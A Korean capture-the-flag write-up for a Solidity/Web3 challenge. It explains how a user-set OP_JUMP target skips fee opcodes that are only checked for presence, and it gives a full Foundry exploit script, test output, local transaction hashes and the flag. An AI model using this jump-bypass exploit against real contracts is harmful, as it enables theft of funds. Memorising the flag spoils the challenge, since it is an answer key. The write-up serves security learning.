## 섹션 1: Challenge Summary

- 챌린지명: `upside-4-ventus`
- 난이도: `4` (디렉터리 레벨 기준)
- 한 줄 설명: Learner가 VM 프로그램을 조립해 실행 윈도우를 통과하고 `vOUT` 300 ether 이상을 확보하면 풀리는 퍼즐형 Web3 챌린지입니다.

`isSolved()` 전체 코드는 아래와 같습니다.

```solidity
function isSolved() external view returns (bool) {
    require(challenger != address(0), "Challenge not registered");
    return solvedByLearner[challenger];
}
```

쉽게 말해, 먼저 `register()`로 `challenger`가 정해져 있어야 하고, 그 주소의 `solvedByLearner` 값이 `true`가 되어야 최종 성공입니다.

| filename | 역할 (한국어) |
|---|---|
| `source/Challenge.sol` | 챌린지 진입점, 단일 등록, 최종 `isSolved()` 판정 |
| `source/BaseChallenge.sol` | learner 등록/초기화/solve 공통 라이프사이클 |
| `source/VentusProgramArena.sol` | 프로그램 드래프트, witness 검증, 실행/체크포인트, 최종 `_verify` 핵심 로직 |
| `source/VentusRouter.sol` | VM 기반 스왑 엔진 |
| `source/VentusVault.sol` | 가상 슬롯 기반 자산 pull/push 관리 |
| `source/VentusToken.sol` | `vIN`, `vOUT` 토큰 구현 |
| `source/VentusMaker.sol` | Arena가 제어하는 maker 실행 프록시 |

## 섹션 2: Root Cause

비유로 먼저 보면, "문 잠금장치(수수료 opcode)는 달아놨는데, 복도 중간 지름길 점프(OP_JUMP)로 잠금장치를 지나치고 마지막 방(OP_XYC_SWAP)으로 바로 들어갈 수 있는 구조"입니다.

- 취약점 분류: `Business Logic / Control-Flow Bypass` (프로그래머블 VM 설계 취약 구성)

취약 코드 스니펫:
- `source/VentusProgramArena.sol:349-355` (점프 타깃을 learner가 설정)
- `source/VentusProgramArena.sol:1225-1288` (opcode "존재"만 검증)

```solidity
function stageControlTarget(uint16 jumpTarget) external {
    address learner = _activeLearner();
    ProgramDraft storage draft = _draftByLearner[learner];
    _requireDraftStage(draft, _DRAFT_CONTROL_TOKEN);

    draft.jumpTarget = jumpTarget;
    _advanceDraftStage(
        draft,
        _DRAFT_CONTROL_TARGET,
        abi.encodePacked(jumpTarget)
    );
}

// ...

if (opcode == OP_JUMP) {
    if (argsLength != 2) revert ProgramDecodeError(pc);
    uint16 target = _readU16(program, argsStart);
    if (target >= programLength)
        revert ProgramJumpTargetOutOfRange(target, programLength);
    hasControl = true;
}

// ...

if (!hasControl) revert ProgramMissingControlFlow();
_requireBit(mask, _M_DEADLINE, OP_DEADLINE);
_requireBit(mask, _M_SALT, OP_SALT);
_requireBit(mask, _M_XYC, OP_XYC_SWAP);
_requireBit(mask, _M_FLAT, OP_FLAT_FEE);
_requireBit(mask, _M_PROGRESSIVE, OP_PROGRESSIVE_FEE);
_requireBit(mask, _M_PROTOCOL, OP_PROTOCOL_FEE);
```

라인별 문제점 설명:
- `draft.jumpTarget = jumpTarget;`: learner가 점프 목적지를 직접 넣을 수 있습니다.
- `target >= programLength`만 검사: 점프가 "프로그램 안"에만 있으면 통과합니다. "중요 opcode를 실제로 거치는지"는 검증하지 않습니다.
- `_requireBit(mask, ...)`: 각 opcode가 바이트코드에 "존재"하기만 하면 통과합니다. 실행 경로에서 건너뛰어도 허용됩니다.
- 결과: 수수료 opcode들을 프로그램에 형식상 넣어두고도, 점프로 `OP_XYC_SWAP`에 바로 진입하는 경로가 열립니다.

## 섹션 3: Threat Model / Threat Scenario

### 6축 분류

| 축 | 한국어 설명 | 코드 근거 |
|---|---|---|
| Actor | 등록된 Learner EOA가 드래프트/실행 전이를 직접 수행 | `source/BaseChallenge.sol:21-43`, `source/VentusProgramArena.sol:896-900` |
| Entity | `VentusProgramArena`가 프로그램 조립/검증/실행의 중심 경계 | `source/VentusProgramArena.sol:288-792` |
| Asset | `solvedByLearner[challenger]`, learner의 `tokenOut` 증가량, witness 체인 무결성 | `source/Challenge.sol:30-33`, `source/VentusProgramArena.sol:818-822` |
| Flow | `register -> draft commit -> execution slices -> finalize/seal -> solve` | `source/Challenge.sol:19-25`, `source/VentusProgramArena.sol:464-792`, `source/BaseChallenge.sol:40-47` |
| Status | draft stage, execution window 상태(open/finalized/sealed), sliceCount 진행 | `source/VentusProgramArena.sol:80-120`, `source/VentusProgramArena.sol:744-792` |
| Control | `_activeLearner`, draft stage require, witness hash 일치 조건 | `source/VentusProgramArena.sol:321-369`, `source/VentusProgramArena.sol:642-704` |

위협 시나리오 문장:

```text
실행 경로 검증이 없는 control-flow 검증 약점 때문에,
등록된 learner가 commitProgramDraft() EntryPoint를 통해
Router 주문 프로그램에 작용하여
learner의 tokenOut 증가(및 solved 상태)에 영향을 줄 수 있다.
```

- 매칭 Core Pattern: `Pattern 01 (Actor -> Entity -> Asset)`

공격 흐름:

```text
Step 1: register()로 learner 등록/초기화
  → Result: challenger/learner 상태 확정, vIN 12 ether 확보

Step 2: draft에서 OP_JUMP target=33으로 프로그램 조립 후 commit
  → Result: fee opcode를 실질 우회하는 swap 진입 경로 생성

Step 3: execution slice를 3회 수행하고 checkpoint 누적
  → Result: receivedOut 누적이 REQUIRED_OUT_DELTA(300 ether) 초과

Step 4: preFinalize/finalize/seal 후 solve() 호출
  → Result: _verifyA~I 통과, isSolved() = true
```

## 섹션 4: Solution (Exploit)

전략 선택 근거:
- `notes/fp-tp-triage.md`에서 S-01만 TP로 분류됐고, `isSolved()`까지 정적 경로가 닫힌 유일한 시나리오였습니다.
- S-02/S-04/S-05는 Inconclusive, S-03은 FP라서 단일 TP 경로(S-01)만 채택했습니다.

공격 전제조건 체크리스트:
- [x] `register()`를 아직 아무도 실행하지 않은 인스턴스
- [x] learner가 `vIN` 12 ether를 보유 (초기화 시 지급)
- [x] `tokenIn.approve(challenge, 12 ether)` 선행
- [x] witness 값들을 온체인 수식과 동일하게 계산
- [x] 최소 3회 checkpoint 수행 후 finalize/seal/solve 순서 준수

전체 익스플로잇 컨트랙트 코드 (`poc/script/Solve.s.sol` 기반, 한국어 인라인 주석 추가):

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Script.sol";
import "source/Challenge.sol";
import "../src/Solve.sol";

contract SolveScript is Script {
    // 실행 창 상태를 로컬에서도 동일하게 추적해 witness 계산과 맞춘다.
    bytes32 public programHash;
    bytes32 public draftWitness;
    bytes32 public checkpointAnchor;
    uint256 public spentIn;
    uint256 public receivedOut;
    uint256 public sliceCount;

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        address challengeAddr = vm.envAddress("CONTRACT_ADDRESS");
        Challenge challenge = Challenge(challengeAddr);

        vm.startBroadcast(pk);

        // 1) 등록 + tokenIn 사용 승인
        challenge.register();
        challenge.tokenIn().approve(challengeAddr, 12 ether);

        // 2) 드래프트 시작: OP_JUMP를 이용해 offset 33(OP_XYC_SWAP)로 점프 경로 구성
        uint40 deadline = uint40(block.timestamp + 2 hours);
        challenge.beginProgramDraft(deadline);
        challenge.stageControlOpcode(3);          // OP_JUMP
        challenge.stageControlToken(address(0));  // JUMP 제약 충족
        challenge.stageControlTarget(33);         // OP_XYC_SWAP 위치

        // controlNote는 온체인 계산식과 byte 단위로 동일해야 commitControlSegment 통과
        bytes32 trace0 = SolveLib.traceAfterBegin(attacker, challengeAddr, deadline);
        bytes32 trace1 = SolveLib.traceAfterControlOpcode(trace0);
        bytes32 trace2 = SolveLib.traceAfterControlToken(trace1);
        bytes32 trace3 = SolveLib.traceAfterControlTarget(trace2);

        bytes32 controlNote = SolveLib.computeControlNote(
            attacker,
            challengeAddr,
            deadline,
            trace3,
            12 ether,
            12 ether,
            SolveLib.problemHash()
        );

        challenge.commitControlSegment(controlNote);

        // 형식 검증을 통과하기 위해 required fee/salt/swap opcode는 모두 append
        challenge.appendFlatFeeSegment(1000);
        challenge.appendProgressiveFeeSegment(600);
        challenge.appendProtocolFeeSegment(1000);
        challenge.appendSaltSegment(bytes8(0));
        challenge.appendSwapSegment();

        // 3) 프로그램 커밋 및 증인(attest/arm) 단계
        programHash = challenge.commitProgramDraft();

        draftWitness = SolveLib.computeDraftWitness(
            attacker,
            challengeAddr,
            challenge.programmableOrderId(),
            programHash,
            12 ether,
            0,
            12 ether,
            SolveLib.problemHash()
        );
        challenge.attestProgramDraft(draftWitness);

        bytes32 armWitness = SolveLib.computeExecutionWindowArm(
            attacker,
            challengeAddr,
            challenge.programmableOrderId(),
            programHash,
            draftWitness,
            12 ether,
            0,
            12 ether,
            SolveLib.problemHash()
        );
        challenge.armExecutionWindow(armWitness);

        // 4) 실행 창 오픈 + 초기 anchor 설정
        challenge.openExecutionWindow(challenge.programmableOrderId());
        checkpointAnchor = SolveLib.computeInitialCheckpointAnchor(
            attacker,
            challenge.programmableOrderId(),
            programHash,
            12 ether,
            0
        );

        spentIn = 0;
        receivedOut = 0;
        sliceCount = 0;

        // 5) fills=4로 3회 실행해 누적 out을 300 ether 이상으로 만든다.
        _doSlice(challenge, attacker, 4);
        _doSlice(challenge, attacker, 4);
        _doSlice(challenge, attacker, 4);

        // 6) finalize 체인 완료 후 solve
        bytes32 preFinalWitness = SolveLib.computePreFinalizeWitness(
            attacker,
            challengeAddr,
            challenge.programmableOrderId(),
            checkpointAnchor,
            sliceCount,
            spentIn,
            receivedOut,
            programHash
        );

        challenge.preFinalizeExecutionWindow(preFinalWitness);
        challenge.finalizeExecutionWindow();
        challenge.sealExecutionWindow(preFinalWitness);

        challenge.solve();

        vm.stopBroadcast();
    }

    function _doSlice(
        Challenge challenge,
        address attacker,
        uint256 fills
    ) internal {
        uint256 orderId = challenge.programmableOrderId();

        // stage note를 정확히 맞춰야 execute가 허용된다.
        bytes32 sliceNote = SolveLib.computeExecutionSliceNote(
            attacker,
            address(challenge),
            orderId,
            checkpointAnchor,
            sliceCount + 1,
            fills,
            programHash,
            draftWitness
        );
        challenge.stageExecutionSlice(fills, sliceNote);

        // 실제 스왑 실행
        (, uint256 amountOut) = challenge.executeExecutionSlice(fills);
        uint256 amountIn = fills * 1 ether;

        // checkpoint witness를 누적 상태와 맞춰 제출
        bytes32 cpWitness = SolveLib.computeCheckpointWitness(
            attacker,
            orderId,
            checkpointAnchor,
            sliceCount + 1,
            spentIn + amountIn,
            receivedOut + amountOut,
            programHash
        );
        challenge.checkpointExecution(cpWitness);

        // 다음 slice를 위한 로컬 상태 업데이트
        spentIn += amountIn;
        receivedOut += amountOut;
        sliceCount += 1;

        checkpointAnchor = SolveLib.updateCheckpointAnchor(
            checkpointAnchor,
            cpWitness,
            sliceCount,
            spentIn,
            receivedOut
        );
    }
}
```

`forge test` 결과:

```text
Ran 1 test for test/Solve.t.sol:SolveTest
[PASS] testExploit() (gas: 7866314)
Suite result: ok. 1 passed; 0 failed; 0 skipped
```

온체인 트랜잭션 해시 및 브로드캐스트 요약:
- 요청된 근거 파일 `evidence/tx/.txt`는 현재 저장소에 존재하지 않았습니다.
- 대신 남아있는 브로드캐스트 JSON(`poc/broadcast/Solve.s.sol/31337/run-latest.json`) 기준으로 최종 주요 호출 해시는 다음과 같습니다.
  - `preFinalizeExecutionWindow`: `0xb24bde34893f358f9fbe08fee0273d22d6b5c60a0e3e9ab1efa772793b97ad08`
  - `finalizeExecutionWindow`: `0x39902dc465178a2c075f1ba8737f6b7a21cda6070656e4bcf1b54506857fb255`
  - `sealExecutionWindow`: `0x6964e0f2ca30a954adf63a267a04b023cd636016795c47e342e521092724c4a1`
  - `solve()`: `0xca3b64dae72c8246ff2a0552c033911c49fce98bb22e12a56be6c38c31a0ced3`
- 참고: 위 로그는 체인 ID `31337`(로컬 브로드캐스트 산출물)입니다.

## 섹션 5: Flag

```text
UPSIDE{5cfa8bb1a43a9f7153b19c9eb6e27622aae9b92bbbed2347517ddf6dc7fe65c0}
```

## 섹션 6: Thought Process

첫 파일은 `source/Challenge.sol`을 읽었습니다. 이유는 성공 조건(`isSolved`)과 진입점(`register`)이 가장 짧은 경로로 정리되어 있기 때문입니다. 여기서 `challenger = tx.origin`과 단일 등록 제약을 먼저 확인했고, 이후 `source/BaseChallenge.sol`에서 `solve()` 역시 `tx.origin` 기준이라는 점을 붙였습니다.

첫 의심은 `source/VentusProgramArena.sol`의 드래프트/검증 구간에서 나왔습니다. 특히 learner가 `stageControlTarget(33)`으로 점프 위치를 고를 수 있고, `_validateProgram()`이 opcode 실행 경로가 아니라 opcode 존재만 확인한다는 점에서 "형식은 맞추되 실질 로직을 우회"할 수 있겠다고 봤습니다.

중간에 버린 가설(FP)도 있었습니다. 예를 들어 Router->Vault 경로를 free-drain으로 볼 수 있는지 검토했지만, `swap()`에서 input 전송 실패 시 전체 트랜잭션이 롤백되므로 무상 유출은 성립하지 않아 FP로 정리했습니다.

TP를 확정한 증거는 두 가지였습니다. 첫째, `notes/fp-tp-triage.md`에서 S-01이 유일 TP였고 `isSolved()`까지 경로가 닫혀 있었습니다. 둘째, `poc/test/Solve.t.sol`의 `testExploit()`을 실제 실행해 `[PASS]`로 동적 검증까지 확인했습니다.

개발 중 장애물은 witness 계산이었습니다. 해시 인코딩 순서가 한 바이트라도 어긋나면 `commitControlSegment`, `stageExecutionSlice`, `checkpointExecution`에서 즉시 revert가 나기 때문에, `poc/src/Solve.sol`의 `SolveLib` 함수와 온체인 수식을 1:1로 맞춰 해결했습니다.

## 섹션 7: AI Contribution

| Phase | Skill used | AI가 구체적으로 기여한 내용 | 사람이 직접 결정한 내용 |
|---|---|---|---|
| 1 | Threat Modeling / Scenario Analysis | 엔트리포인트 기준으로 Actor-Entity-Asset 흐름을 분해하고 S-01~S-05 시나리오를 생성함 | 어떤 시나리오를 최종 검증 대상으로 밀지 우선순위 결정 |
| 2 | Static Analysis | `stageControlTarget` + `_validateProgram`의 실행경로 미검증 결합을 코드 라인 근거로 정리함 | 이 이슈를 주 취약점(루트 원인)으로 채택 |
| 3 | Dynamic Analysis | `SolveLib` 해시 계산 경로를 기반으로 `Solve.t.sol`/`Solve.s.sol`의 실행 순서를 검증하고 `forge test` 통과를 확인함 | fills 횟수(3회), deadline 값, 운영 파라미터 선택 |
| 4 | FP / TP Evaluation + Exploit Dev | S-01을 TP로 고정하고 나머지 후보를 FP/Inconclusive로 분류해 단일 경로 익스플로잇 문서화 | 최종 제출용 보고서 톤/구성, 증거 파일 관리 및 제출 판단 |
